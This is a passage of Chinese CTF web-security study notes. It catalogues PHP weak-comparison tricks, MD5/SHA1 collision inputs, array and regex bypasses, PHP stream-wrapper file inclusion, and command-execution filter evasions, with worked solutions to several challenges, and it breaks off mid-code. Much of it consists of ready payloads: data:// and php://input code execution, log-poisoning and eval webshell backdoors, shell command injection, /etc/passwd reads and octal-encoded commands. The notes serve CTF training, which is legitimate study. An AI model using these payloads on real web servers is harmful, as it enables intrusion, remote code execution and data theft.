使用 `getallheaders()` 获取当前请求的所有 HTTP 标头，并返回一个数组

#### pos()

`pos()` 函数是 PHP 中的一个内置函数，用于返回数组中当前元素的值。它是 `current()` 函数的别名，二者功能完全相同

**参数**

- `$array`：必需，指定要操作的数组。

**返回值**

返回数组中当前指针所指向的元素的值。如果指针超出了数组的范围，则返回 `false`。

**使用示例**

```php
<?php
$array = array(1, 2, 3, 4, 5);
echo pos($array); // 输出 1，因为指针最初指向第一个元素

next($array); // 移动指针到下一个元素
echo pos($array); // 输出 2

next($array);
echo pos($array); // 输出 3
?>
```

#### array_reverse()

这个函数用于反转数组的顺序。它接收一个数组作为参数，并返回一个新的数组，其元素顺序与原数组相反

可以结合pos()和eval()使用，比如

```
Host: example.com
User-Agent: Mozilla/5.0
Accept: text/html
X-Custom-Header: <?php phpinfo(); ?>
```

1. `getallheaders()` 返回的数组是：

   ```php
   [
       'Host' => 'example.com',
       'User-Agent' => 'Mozilla/5.0',
       'Accept' => 'text/html',
       'X-Custom-Header' => '<?php phpinfo(); ?>'
   ]
   ```
2. `array_reverse()` 反转后的数组是：

   ```php
   [
       'X-Custom-Header' => '<?php phpinfo(); ?>',
       'Accept' => 'text/html',
       'User-Agent' => 'Mozilla/5.0',
       'Host' => 'example.com'
   ]
   ```
3. `pos()` 获取反转后数组的第一个元素，即 `'<?php phpinfo(); ?>'`。
4. `eval()` 尝试执行这个字符串作为 PHP 代码。如果字符串是有效的 PHP 代码，它会被执行。

#### highlight_file()

`highlight_file`用于将一个文件的内容作为HTML语法高亮显示。它会显示文件的源代码，其中每个元素使用HTML标记进行语法高亮

### 比较

[php 弱类型总结 - Mrsm1th - 博客园](https://www.cnblogs.com/Mrsm1th/p/6745532.html)

[CTF-WEB：PHP 弱类型 - 乌漆WhiteMoon - 博客园](https://www.cnblogs.com/linfangnan/p/13411103.html)

php中有两种比较

```
a == b
a === b
```

两个等于在比较的时候，会将字符串类型转化成相同的再比较

比如:

```
a = 123
b = '123a'
```

这两个其实是相等的，这在绕过检测中是非常重要的

比如让判断 **a == 123**，但又规定a不允许为数字，就可以利用弱比较来绕过

还有一些：

```php
<?php
var_dump("admin"==0);  //true
var_dump("1admin"==1); //true 因为直接转化成1
var_dump("admin1"==1) //false
var_dump("admin1"==0) //true
var_dump("0e123456"=="0e4456789"); //true
?>

    //"0e123456"=="0e456789"相互比较的时候，会将0e这类字符串识别为科学技术法的数字，0的无论多少次方都是零，所以相等
```

对于数字这一块，如果要求 **a > 10000**，但是又要求a不能超过四位数，就可以用科学计数法来绕过

比如给个 a = 1e6就可以了

例题：

```php
$num=$_GET['num'];
if(!is_numeric($num))
{
      echo $num;
      if($num==1)
            echo 'flag{**********}';
}
```

直接传 **num = 1abc** 即可

#### **MD5弱比较**

**MD5 信息摘要算法** 是一种被广泛使用的密码散列函数，可以产生出一个 128 位（16字节）的散列值用于确保信息传输完整一致。而 PHP 在处理哈希字符串时，“0e” 开头的值利用 “==” 判断相等时会被视为 0。所以如果两个不同的密码经过哈希以后，其哈希值都是以 ”0E” 开头的，那么 PHP 将会认为他们相同，这就是所谓的 **MD5 碰撞漏洞**

因为当hash开头为0e后全为数字的话，进行比较时就会将其当做科学计数法来计算，用计算出的结果来进行比较

```
md5($str1)=0e420233178946742799316739797882
md5($str2) == '0'	//true
```

这里给出以下两段字符串，用于绕过MD5的弱比较，

常见形式：md5($a) == md5($b) && $a !== $b

```
s878926199a
0e545993274517709034328855841020

s155964671a
0e342768416822451524974117254469
```

#### MD5弱比较（分别为数字和字母）

比如看到以下类似的

```php
if (isset($_POST['ctype']) && isset($_POST['is_num'])) {
    $ctype = strrev($_POST['ctype']);
    $is_num = strrev($_POST['is_num']);
    if (ctype_alpha($ctype) && is_numeric($is_num) && md5($ctype) == md5($is_num)) {
        $checker_2 = TRUE;
    }
}
```

其中 `ctype_alpha()` 是检查是不是纯字母的

这里我们可以用以下来绕过（下面是倒置过的）

```
OZDCKNQ
807016042
```

没倒置的

```
md5加密之后前两位为0e 的纯数字:
240610708  314282422   571579406   903251147
md5加密之后前两位为0e 的纯字母:
QLTHNDT   QNKCDZO    EEIZDOI   TUFEPMC
```

[[NSSRound#16 Basic]了解过PHP特性吗 | NSSCTF](https://www.nssctf.cn/problem/5059)

#### MD5强碰撞

遇到 **md5($_GET[‘username’]) === md5($_GET[‘password’])**

你让

```
a[] = 1
b[] = 1
```

因为hash解析不了数组，会直接返回NULL，这样两边都是NULL，也是能返回true的

**string转换后的md5强比较**

```
<?php
//here is level 2
error_reporting(0);
include "str.php";
if (isset($_POST['array1']) && isset($_POST['array2'])){
    $a1 = (string)$_POST['array1'];
    $a2 = (string)$_POST['array2'];
    if ($a1 == $a2){
        die("????");
    }
    if (md5($a1) === md5($a2)){
        echo $level3;
    }
    else{
        die("level 2 failed ...");
    }

}
else{
    show_source(__FILE__);
}
?>
```

array1[]=1&array2[]=2本来觉得数组绕过就可以可是，发现输出了????

原因是php的数组在进行string强制转换时，会将数组转换为NULL类型 null=null就成立了，没绕过去

所以我们需要一个，**md5前不相等，而md5后全等的**

```
array1=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%00%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%55%5d%83%60%fb%5f%07%fe%a2&array2=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%02%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%d5%5d%83%60%fb%5f%07%fe%a2
```

#### SHA1强碰撞

```
array1=%25PDF-1.3%0A%25%E2%E3%CF%D3%0A%0A%0A1%200%20obj%0A%3C%3C/Width%202%200%20R/Height%203%200%20R/Type%204%200%20R/Subtype%205%200%20R/Filter%206%200%20R/ColorSpace%207%200%20R/Length%208%200%20R/BitsPerComponent%208%3E%3E%0Astream%0A%FF%D8%FF%FE%00%24SHA-1%20is%20dead%21%21%21%21%21%85/%EC%09%239u%9C9%B1%A1%C6%3CL%97%E1%FF%FE%01%7FF%DC%93%A6%B6%7E%01%3B%02%9A%AA%1D%B2V%0BE%CAg%D6%88%C7%F8K%8CLy%1F%E0%2B%3D%F6%14%F8m%B1i%09%01%C5kE%C1S%0A%FE%DF%B7%608%E9rr/%E7%ADr%8F%0EI%04%E0F%C20W%0F%E9%D4%13%98%AB%E1.%F5%BC%94%2B%E35B%A4%80-%98%B5%D7%0F%2A3.%C3%7F%AC5%14%E7M%DC%0F%2C%C1%A8t%CD%0Cx0Z%21Vda0%97%89%60k%D0%BF%3F%98%CD%A8%04F%29%A1&array2=%25PDF-1.3%0A%25%E2%E3%CF%D3%0A%0A%0A1%200%20obj%0A%3C%3C/Width%202%200%20R/Height%203%200%20R/Type%204%200%20R/Subtype%205%200%20R/Filter%206%200%20R/ColorSpace%207%200%20R/Length%208%200%20R/BitsPerComponent%208%3E%3E%0Astream%0A%FF%D8%FF%FE%00%24SHA-1%20is%20dead%21%21%21%21%21%85/%EC%09%239u%9C9%B1%A1%C6%3CL%97%E1%FF%FE%01sF%DC%91f%B6%7E%11%8F%02%9A%B6%21%B2V%0F%F9%CAg%CC%A8%C7%F8%5B%A8Ly%03%0C%2B%3D%E2%18%F8m%B3%A9%09%01%D5%DFE%C1O%26%FE%DF%B3%DC8%E9j%C2/%E7%BDr%8F%0EE%BC%E0F%D2%3CW%0F%EB%14%13%98%BBU.%F5%A0%A8%2B%E31%FE%A4%807%B8%B5%D7%1F%0E3.%DF%93%AC5%00%EBM%DC%0D%EC%C1%A8dy%0Cx%2Cv%21V%60%DD0%97%91%D0k%D0%AF%3F%98%CD%A4%BCF%29%B1
```

直接上这个就可以，记得改一下变量名字

#### 要求MD5和SHA1分别相等

```
a = 1
b = '1'

或者

a = 0
b = 0E1
```

Error类

```
$c->a=new Error("a",1);$c->b=new Error("a",2)
```

[BUUCTF在线评测| 极客大挑战 GrearPHP](https://buuoj.cn/challenges#[极客大挑战 2020]Greatphp)

#### URL二次编码绕过

题目的源码如下，首先题目需要输入变量 id，且变量 id 不能包含字符串 “hackerDJ”。接着使用 urldecode() 函数进行 url 解码，需要令解码后的字符串等于 “hackerDJ”

```php
Copy Highlighter-hljs<?php
if(eregi("hackerDJ",$_GET[id])) {
      echo("not allowed!");
      exit();
}
$_GET[id] = urldecode($_GET[id]);
if($_GET[id] == "hackerDJ"){
      echo "Access granted!";
      echo "flag";
}
?>
```

在 URL 编辑框中可以使用 URL-encode 来替代字符，例如 “h” 的 URL 编码是 “%68”，此时输入 “%68ackerDJ” 等同于输入 “hackerDJ”。由于源码会使用 urldecode() 函数进行 url 解码，因此可以对 “%68ackerDJ” 进行 url 编码，让传入的字符串通过第一个条件语句，在解码之后通过第二个分支语句。所以提交的 payload 应该是 “%68ackerDJ” 的 URL 编码

```bash
?id = %2568ackerDJ
```

### 数组绕过正则匹配

PHP中正则函数（如`preg_match()`）会将数组参数转换为字符串“Array”，这使得数组可绕过正则匹配

```php
<?php
if (preg_match('/^[a-zA-Z]+$/', $_GET['input'])) {
    echo "Valid input";
} else {
    echo "Invalid input";
}
?>
```

**构造payload**:

```
?input[]=test
```

`preg_match()`将其转为字符串“Array”，从而绕过正则检测

### extract覆盖漏洞

`extract()`函数用于将数组元素导入当前符号表，若数组由外部输入控制，可能导致变量覆盖

**原因**： `extract()`未对输入数组进行充分过滤，攻击者可构造恶意数组覆盖现有变量

**应用**：在代码中使用`extract()`处理外部可控数组时，攻击者可覆盖关键变量，改变程序逻辑

**示例代码**：

```php
<?php
$a = 'original';
extract($_GET['data']);
echo $a;
?>
```

**构造payload**：

```
?data[]=a&data[]=hacked
```

这样，`extract()`将`data`数组元素导入符号表，覆盖了变量`$a`，使其变为“hacked”

### 数组绕过strcmp比较

`strcmp()`函数比较两个字符串，若参数类型不同会进行类型转换，数组转为NULL，比较时NULL与空字符串视为相等

```php
<?php
if (strcmp($_GET['input'], 'secret') === 0) {
    echo "Access granted";
} else {
    echo "Access denied";
}
?>
```

**构造payload**:

```
?input[]=secret
```

`$_GET['input']`是数组，`strcmp()`将其转为NULL，与空字符串比较返回0，导致验证被绕过

### creat_function()代码注入

```
creat_function函数根据传递的参数创建匿名函数，并为其返回唯一名称
语法：
create_function(string $args,string $code)
string $args 声明的函数变量部分

string $code 执行的方法代码部分
```

例子：

```php
<?php
$newfunc = create_function('$a, $b', 'return $a + $b;');
```

那么相当于创建了一个函数：

```
function newfunc($a,$b){
	return $a + $b;
}
```

好了，明白了以上原理，来看以下注入代码：

```php
<?php
$id = $_GET['id'];
$str = 'echo '.$id.';';
$ft = creat_function('$id',$str);
$ft($id);
?>
```

上面代码的意思就是创建了以下函数：

```
<?php
function ft($id){
	echo $id;
}
```

如果你给 `id` 赋值 `;}phpinfo();/*`，相当于把前面的函数提前闭合而后面又执行一个phpinfo()，从而达到一个RCE的效果

**PS：**从 PHP 7.2.0 开始，`create_function` 被废弃，在 PHP 8.0.0 中，该函数已被删除

### PHP伪协议

![img](https://i-blog.csdnimg.cn/blog_migrate/f4f460a7e99d561e19b63142a1cf9751.png)

#### **data伪协议**

`data://[<MIME-type>][;charset=][;base64],<data>`

- **MIME-type：**指定数据的类型，默认是 text/plain。
- **charset：**指定数据的编码类型，如 utf-8。
- **base64：**如果使用 Base64 编码，则加上该标识。
- **data：**实际的数据内容。

**text/plain 的具体含义**

**text/plain MIME 类型：**

1. 表示数据是普通文本文件，没有任何特定的格式或编码。
2. 在 PHP 的文件包含漏洞中，当使用 data://text/plain 时，PHP 会将数据视为纯文本进行读取。
3. 但是，如果该文本数据本身是 PHP 代码（如`<?php system('ls'); ?>`），且它被 include()、require() 等函数加载，那么它会被当作 PHP 代码解析和执行。

**data://text/plain 的实际作用**

在 LFI 漏洞中使用 data://text/plain 可以让我们通过 URL 注入 PHP 代码，并且这些代码会在服务器端执行。

**示例：执行系统命令**

**URL：**

`?file=data://text/plain,<?php system('ls'); ?>`

**解释：**

- data:// 告诉 PHP 加载内联数据。
- text/plain 表示数据是纯文本类型，但在通过 include() 加载时，PHP 会解析文本中的代码片段（如 `<?php system('ls'); ?>`），并将其执行。

#### php://filter

```
?file=php://filter/read=convert.base64-encode/resource=flag.php

?file=php://filter/convert.base64-encode/index/resource=flag(.php)有时候不需要括号
```

或者可以用UTF-7

```php
php://filter/convert.iconv.UTF-8.UTF-7/resource=flag.php

<?php
$a = "+ADw?php +ACQ-flag+AD0'cyberpeace+AHs-79013c3265f804bbbd60aedc255313f3+AH0'+ADs";

// 这里的a放回显出来的内容

$b = iconv("UTF-7,"UTF-8",$a);
echo($b);
```

#### php://input

```php
?a=include$_GET[x]&x=php://input

POST:
<?php system("ls -lah")?>
//<?php system("tac flag.php")?>
```

## RCE

[RCE（远程代码执行漏洞）函数&命令&绕过总结 - 星海河 - 博客园](https://www.cnblogs.com/xinghaihe/p/18723674)

[以一道CTF题目看无参数RCE - 泠涯 - 博客园](https://www.cnblogs.com/hello-there/p/12880566.html)

[CTF中的RCE绕过-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/2393421)

### 工具

引流一下： [PureStream108/PureWaf: 旨在解决CTF中遇到的命令Waf](https://github.com/PureStream108/PureWaf)

### 概念

RCE，即**远程代码执行**（Remote Code Execution），远程命令/代码执行漏洞，简称为RCE漏洞，可以直接向服务器后台远程注入操作系统的命令或者代码，从而拿到服务器后台的权限。RCE分为远程执行命令（执行ping命令）和远程代码执行eval

**RCE命令注入分类**

- 无过滤
- 过滤cat
- 过滤空格
- 过滤目录分隔符
- 过滤运算符
- 综合过滤练习

### RCE绕过指南

#### 命令绕过

**命令执行函数：**

```
system()               输出并返回最后一行shell结果。
exec()                 不输出结果，返回最后一行shell结果，所有结果可以保存到一个返回的数组里面。
passthru()             只调用命令，把命令的运行结果原样地直接输出到标准输出设备上//替换system
echo+``                ?c=echo `tac flag.php`;
shell_exec()
popen()/proc_open()
print(`cat /flag`)
```

**输出函数：**

```
ls      列出目录并输出
cat     由第一行开始显示内容，并将所有内容输出
tac     从最后一行倒序显示内容，并将所有内容输出
nl      类似于cat -n，显示时输出行号
more    根据窗口大小，一页一页的现实文件内容
less    和more类似，但其优点可以往前翻页，而且进行可以搜索字符
head    只显示头几行
tail    只显示最后几行
sort    文件内容进行行间的排序并输出文本 sort flag.php
vim     一种编辑器，这个也可以查看
od      以二进制的方式读取档案内容
vi      一种编辑器 vi flag.php
strings  在对象文件或二进制文件中查找可打印的字符串, 在当前目录中，查找后缀有 file 字样的文件中包含 test 字符串的文件，并打印出该字符串的行。此时，可以使用如下命令： grep test *file strings
paste	把每个文件以列对列的方式，一列列地加以合并
grep	查询文件中包含某个特定字符串的行并输出 grep 'fla' flag.php
sed		一种编辑器，可以用sed -f flag.php读取flag (sed也可以用来删除特定字符)
rev     反转
uniq    删除文件重复行并输出剩余内容，可以用于文件读取。与cat一样，结果在源代码
base64  可以读取flag.php并编码后输出 (/bin/base64)base64 flag.php
mv      对文件进行重命名，通过修改后缀名为txt，可以直接在网页中访问txt文件 mv f?lg.php a.txt
cp      将flag的内容复制到1.txt上，然后访问/1.txt文件读取 cp flag.php 1.txt
awk     awk '{print}' /fla*  打印`/` 目录下所有以 `fla` 开头的文件中的每一行内容
assert  assert(eval($_POST[%27x%27]));
diff	diff / /home 会对根目录 / 和 /home 目录的内容进行比较。输出差异信息
dd 		dd if=/etc/passwd 会将输入数据复制到标准输出（stdout），如果没有指定输出文件（of），数据会直接显示在终端
```

#### 空格绕过

```
${IFS}

/**/

$IFS$9  比如 tac$IFS$9flag.php

%20

%09

<>

<

_

-

%a0
```

#### 等号绕过

`like`

#### _ 绕过

另外在解析中例如，`e_v.a.l`中的`_`会变成 `e.v.a.l`，这时就需要给改成 `e[v.a.l`

`[` 或者是 `+` `\x5f`

#### 八进制绕过

```php
<?php
highlight_file(__FILE__);
function waf($cmd){
    $white_list = ['0','1','2','3','4','5','6','7','8','9','\\','\'','$','<'];
    $cmd_char = str_split($cmd);
    foreach($cmd_char as $char){
        if (!in_array($char, $white_list)){
            die("really ez?");
        }
    }
    return $cmd;
}
$cmd=waf($_GET["cmd"]);
system($cmd);
```

***知识点：linux中使用$’xxx’（xxx为字符的八进制）的形式可以执行任意代码***

```shell
$'\154\163' //执行ls
```

发现可以成功执行

但是八进制的执行方法不能执行带有参数的linux命令，如cat /flag(/flag为参数)或ls -la(-la为参数)

**重定向符号可以代替命令中的空格**

**最终payload**

```shell
$'\143\141\164'<$'\57\146\154\141\147' // cat</flag
```

**编码脚本：**

```python
def encode_to_octal(input_string):
    # 将每个字符转换为其ASCII码的八进制表示
    return ''.join(f'\\{oct(ord(c))[2:]}' for c in input_string)

# 测试
input_string = "cat"
encoded_string = encode_to_octal(input_string)
print(f"Encoded: {encoded_string}")
```

**解码脚本：**

```python
def decode_from_octal(octal_string):
    # 分割八进制字符串，并将每个八进制值转换为字符
    characters = octal_string.split('\\')[1:]  # 去掉空字符串部分
    decoded_string = ''.join(chr(int(oct(c), 8)) for c in characters)
    return decoded_string

# 测试
octal_string = "\\143\\141\\164"
decoded_string = decode_from_octal(octal_string)
print(f"Decoded: {decoded_string}")
```

#### / 绕过

就是让你无法穿越目录

可利用 **;** 拼接命令绕过

`cd ..;cd ..;cd ..;cd ..;cd etc;cat passwd`

#### # 绕过

`--+` `%23`

#### 换行符绕过

对于`?s`正则匹配单行模式下，默认 `.` 不匹配换行符，可以绕过

`%0a`

#### . 绕过

`[]`

#### * 通配符绕过

`tac /f*` 表示输出以 f 开头的文件里的内容

#### ‘ ‘ 空字符匹配绕过

`fl''ag = flag`

#### \ 匹配绕过

`?c=system("tac fl\ag.php")`

`\` 是 **转义字符**，通常用于转义后面的字符，`fl\ag.php` 会被解释为 `flag.php`

#### ? 占位绕过

`?c=system("tac f???????")`

`?` 被用作通配符，代表 **任何单个字符**

在 Linux 中，`f???????` 可以匹配任何以 `f` 开头并包含 7 个任意字符的文件名

#### flag绕过

`f???`

`f""lag`

`f/lag`

`f''lag`

`cmd=echo file_get_contents("/fla"."g");`

#### URL编码绕过

就是例如 `;` 被过滤了，就可以进行URL编码

其他特殊字符也同理

#### php绕过

`<?=`

`<%`

`<?echo ?>`(命令放在里面)

#### and绕过

&&

#### 全部字母绕过

[全角半角转换工具_蛙蛙工具](https://www.iamwawa.cn/quanjiaobanjiao.html)

其中 `111 115` 分别对应 `os` 的 ASCII 码，`99 97 116 32 47 102 108 97 103` 分别对应 `cat /flag` 的 ASCII 码

```
_＿ｉｍｐｏｒｔ_＿(ｃｈｒ(111)+ｃｈｒ(115)).ｓｙｓｔｅｍ(ｃｈｒ(99)+ｃｈｒ(97)+ｃｈｒ(116)+ｃｈｒ(32)+ｃｈｒ(47)+ｃｈｒ(102)+ｃｈｒ(108)+ｃｈｒ(97)+ｃｈｒ(103))
```

#### 传参绕过

**eval函数**

```c
?c=eval($_GET[x]);&x=system("ls");
?c=eval($_GET[x]);&x=system("tac flag.php");
```

**include函数**

```c
?c=include($_GET[x]);&x=php://filter/convert.iconv.UTF8.UTF16/resource=flag.php
```

如果`(`和`;`被过滤：
`%0a` 是 URL 编码中表示换行符（`\n`）的字符。从而使得 `include` 语句和 `$_GET[1]` 的处理被分开，从而绕过过滤机制，不过include函数这里不加`(`也是可以的
php遇到定界符关闭标签会自动在末尾加上一个分号。简单来说，就是php文件中最后一句在?>前可以不写分号

```c
?c=include%0a$_GET[1]?>&1=php://filter/convert.iconv.UTF8.UTF16/resource=flag.php
?c=include$_GET[1]?>&1=php://filter/convert.iconv.UTF8.UTF16/resource=flag.php
```

**日志包含**

既然能够执行文件包含，那么也可以包含日志文件，日志文件中会记录你的UA头，假设我们在UA头中写入后门代码，然后我们包含日志文件，那么就能通过后门代码读取文件

```c
?c=include$_GET[1]?>&1=../../../../var/log/nginx/access.log

User-Agent:<?php eval($_POST['x']);?>
```

**session_start()**

```
?c = session_id(session_start());

Cookies:PHPSESSID=????
```

并在cookies中传入你需要执行的命令

#### 变量挟持绕过

```bash
?c=eval(array_pop(next(get_defined_vars())));

POST传入: 1=system('tac fl*');
```

- **`get_defined_vars()`**
  获取当前作用域中所有定义的变量，返回一个数组，键是变量名，值是对应的变量值
- **`next(get_defined_vars())`**
  将指针移动到数组中的下一个元素，并返回该元素的值。在这里，指针操作的对象是由 `get_defined_vars()` 返回的数组
- **`array_pop(...)`**
  弹出数组的最后一个元素。这里作用在 `next(get_defined_vars())` 的结果上，获取这个数组的最后一个变量值

#### 文件枚举绕过

- **`getcwd()`** 函数返回当前工作目录的路径
- **`scandir()`** 函数列出指定目录中的所有文件和目录，并返回一个包含文件和目录名称的数组
- **`show_source()`** 函数用于显示一个 PHP 文件的源代码
- **`localeconv()`**返回一个包含本地数字及货币格式信息的数组,该数组的第一项就是’.’

这里的`[2]`要多尝试，flag文件的位置不一定会在第2位

```c
?c=show_source(scandir(getcwd())[2]);
```

#### 文件读取绕过

这个函数拼接实际上是上面的复杂版，适用于`[]`被过滤的情况，不能直接遍历`scandir`数组，只能使用指针操作来获取特定文件，由于前两个文件是`.`和`..`，因此用`array_reverse`函数从最后一个文件开始。由于指针操作函数的作用是返回值而非地址，因此不能嵌套使用，利用这种方式只能读取很有限的几个文件

```c
读取最后一个文件
?c=show_source(current(array_reverse(scandir(getcwd()))));
读取倒数第二个元素
?c=show_source(next(array_reverse(scandir(getcwd()))));
```

还可以用另一个函数得到目录

```c
?c=echo highlight_file(current(array_reverse(scandir(pos(localeconv())))));
?c=echo highlight_file(next(array_reverse(scandir(pos(localeconv())))));
```

#### 目录穿越绕过

```c
c=print_r(scandir(dirname(__FILE__)));  // 读取当前目录
c=print_r(scandir(dirname(__DIR__)));   // 读取上级目录
c=print_r(scandir(dirname(dirname(__FILE__))));//读取上级目录
c=print_r(scandir(dirname(dirname(__DIR__))));//读取上上级目录
c=print_r(scandir(dirname(dirname(dirname(dirname(__DIR__))))));
```

- `dirname()` 用于获取路径的目录部分。`dirname('FILE');`返回 ‘.’
- `scandir()` 列出指定目录中的文件和目录，返回一个数组
- `print_r()` 输出变量的易读信息，适合用于调试和查看数组内容
- `__FILE__` `__DIR__`是php中的魔术方法，可以用于获取当前目录与上级目录，通过迭代`dirname`函数就能实现目录遍历
  输出：`Array ( [0] => . [1] => .. [2] => flag.php [3] => index.php )`

#### 读取文件绕过

```
hightlight_file("flag.php")
```

或者可以写文件`<?php highlight_file("var/www/html/includes/flag.php");?>`

这点在PYCC的初赛中有所体现

相似的还有

**show_source()**

**readgzfile()**

**require_once()**

#### open_basedir

`open_basedir` 是 **PHP 层的限制**，只限制 PHP 内置函数（如 `file_get_contents`、`include`），**不限制外部系统命令**

所以你仍然可以用一些Linux命令去读取文件

---

### 无过滤简单命令拼接

[CTFHub](https://www.ctfhub.com/#/skilltree)

```
<?php

$res = FALSE;

if (isset($_GET['ip']) && $_GET['ip']) {
    $cmd = "ping -c 4 {$_GET['ip']}";
    exec($cmd, $res);
}

?>
<?php
if ($res) {
    print_r($res);
}
?>
</pre>

<?php
show_source(__FILE__);
?>

</body>
</html>
```

就是个简单的命令拼接(127.0.0.1;ls)

Shell 提供了多种方式来分隔命令，分号就是其中一种。它的作用是告诉 Shell，将分号前后的命令依次执行，而不考虑前一条命令是否执行成功 。例如，在命令 “`ping -c 4 127.0.0.1;ls /`” 中，Shell 先执行 “`ping -c 4 127.0.0.1`” 命令，不管这个命令是成功（返回 0）还是失败（返回非 0 值），都会接着执行 “`ls /`” 命令

- Enter(换行符)
- && 前一条命令执行成功（返回值为 0）时，才会执行后一条命令
- 双管道符（||）前一条命令执行失败（返回值非 0）时，才会执行后一条命令
- 管道符（|） 将前一条命令的输出作为后一条命令的输入

```php
ls / | grep "txt"  # 列出根目录下包含 "txt" 的文件
```

- 尖括号（ < 和 > ）

  **特点**：
- `>`：将命令输出重定向到文件（覆盖）。
- `>>`：将命令输出追加到文件。
- `<`：将文件内容作为命令的输入。
- E.G：

  ```bash
  ls / > output.txt  # 将 ls 的输出保存到 output.txt
  sort < input.txt   # 将 input.txt 的内容作为 sort 的输入
  ```

---

### 结合php & 过滤命令

**[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]R!C!E!) R!C!E!**

```php
<?php
highlight_file(__FILE__);
if(isset($_POST['password'])&&isset($_POST['e_v.a.l'])){
    $password=md5($_POST['password']);
    $code=$_POST['e_v.a.l'];
    if(substr($password,0,6)==="c4d038"){
        if(!preg_match("/flag|system|pass|cat|ls/i",$code)){
            eval($code);
        }
    }
}
```

直接脚本：

```python
import hashlib

prefix = "c4d038"  # 目标MD5值的前六位
prefix_bytes = prefix.encode()  # 将前缀转换为字节串

for i in range(100000000):
    b = i.to_bytes(22, 'big')
    m = hashlib.md5(str(i).encode()).hexdigest()

    if m.startswith(prefix):
        print(i)
        print(m)
        break

#114514
```

payload：

```
password=114514&e[v.a.l=echo(`nl /f*`);
```

---

**[BUUCTF在线评测](https://buuoj.cn/challenges#[FBCTF2019]RCEService) [FBCTF2019]RCEService**

**源码：**

```php
<?php

putenv('PATH=/home/rceservice/jail'); // 限定了环境变量在这个目录下

if (isset($_REQUEST['cmd'])) {
  $json = $_REQUEST['cmd'];

  if (!is_string($json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } elseif (preg_match('/^.*(alias|bg|bind|break|builtin|case|cd|command|compgen|complete|continue|declare|dirs|disown|echo|enable|eval|exec|exit|export|fc|fg|getopts|hash|help|history|if|jobs|kill|let|local|logout|popd|printf|pushd|pwd|read|readonly|return|set|shift|shopt|source|suspend|test|times|trap|type|typeset|ulimit|umask|unalias|unset|until|wait|while|[\x00-\x1FA-Z0-9!#-\/;-@\[-`|~\x7F]+).*$/', $json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } else {
    echo 'Attempting to run command:<br/>';
    $cmd = json_decode($json, true)['cmd'];
    if ($cmd !== NULL) {
      system($cmd);
    } else {
      echo 'Invalid input';
    }
    echo '<br/><br/>';
  }
}
?>
```

`?cmd=%0a%0a{"cmd":"/bin/cat%20/home/rceservice/flag"}%0a%0a`

---

**[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]Begin of PHP) [NewStarCTF 2023 公开赛道]Begin of PHP**

源码：

```
<?php
error_reporting(0);
highlight_file(__FILE__);

if(isset($_GET['key1']) && isset($_GET['key2'])){
    echo "=Level 1=<br>";
    if($_GET['key1'] !== $_GET['key2'] && md5($_GET['key1']) == md5($_GET['key2'])){
        $flag1 = True;
    }else{
        die("nope,this is level 1");
    }
}

if($flag1){
    echo "=Level 2=<br>";
    if(isset($_POST['key3'])){
        if(md5($_POST['key3']) === sha1($_POST['key3'])){
            $flag2 = True;
        }
    }else{
        die("nope,this is level 2");
    }
}

if($flag2){
    echo "=Level 3=<br>";
    if(isset($_GET['key4'])){
        if(strcmp($_GET['key4'],file_get_contents("/flag")) == 0){
            $flag3 = True;
        }else{
            die("nope,this is level 3");
        }
    }
}

if($flag3){
    echo "=Level 4=<br>";
    if(isset($_GET['key5'])){
        if(!is_numeric($_GET['key5']) && $_GET['key5'] > 2023){
            $flag4 = True;
        }else{
            die("nope,this is level 4");
        }
    }
}

if($flag4){
    echo "=Level 5=<br>";
    extract($_POST);
    foreach($_POST as $var){
        if(preg_match("/[a-zA-Z0-9]/",$var)){
            die("nope,this is level 5");
        }
    }
    if($flag5){
        echo file_get_contents("/flag");
    }else{
        die("nope,this is level 5");
    }
}
```

先看Level1

关于MD5强比较，直接数组绕过即可：

```
?key1[]=1&key2[]=2
```

再看Level2

这里的sha1()函数也是无法处理数组，会返回NULL值，因此严格等于左右相等

所以也直接数组绕过：

```
key3[]=3
```

看Level4

比较两个字符串，如果字符串１与字符串２相等，则返回０，如果字符串１大于字符串２则返回值大于０，如果字符串１小于字符串２则返回值小于０。但是，strcmp()依然无法操作数组，会返回NULL：

```
?key1[]=1&key2[]=2&key4[]=4
```

看Level5

```
key5[]=2024
```

最后：

在这里a-z,A-Z,0-9全被过滤了，就要用非字母和数字的方式将其绕过，用POST方式传递

```php
flag5=.
```

---

**CMCTF2025 函数重生版**

```php
<?php
highlight_file(__FILE__);
if(isset($_GET['i'])){
    switch(strtolower(substr($_GET['i'],0,6))){
        default:
        if(!preg_match('/php|flag|zlib|ftp|system|shell_exec|exec|file_get_contents|proc_open|fopen|fgets|file_put_contents|file|fread|readfile|stream_get_contents|cat|more|tac|\:|\]|\[|\+|\-|\*|\eval|\^|\`|\"|\<|\>|\\|\/|\ssh/i',$_GET['i'])){
            eval($_GET['i']);
        }else{
            die('error');
        }break;
    }
}
```

这里没过滤大括号和单引号，可以采用一个{}来代替[]，然后参数逃逸一下

```
?i=eval($_GET{%27a%27});&a=assert(eval($_POST[%27x%27]));
```

可以直接蚁剑连

---

**2025H&NCTF Really_Ez_Rce**

```php
<?php
header('Content-Type: text/html; charset=utf-8');
highlight_file(__FILE__);
error_reporting(0);

if (isset($_REQUEST['Number'])) {
    $inputNumber = $_REQUEST['Number'];

    if (preg_match('/\d/', $inputNumber)) {
        die("不行不行,不能这样");
    }

    if (intval($inputNumber)) {
        echo "OK,接下来你知道该怎么做吗";

        if (isset($_POST['cmd'])) {
            $cmd = $_POST['cmd'];

            if (!preg_match(
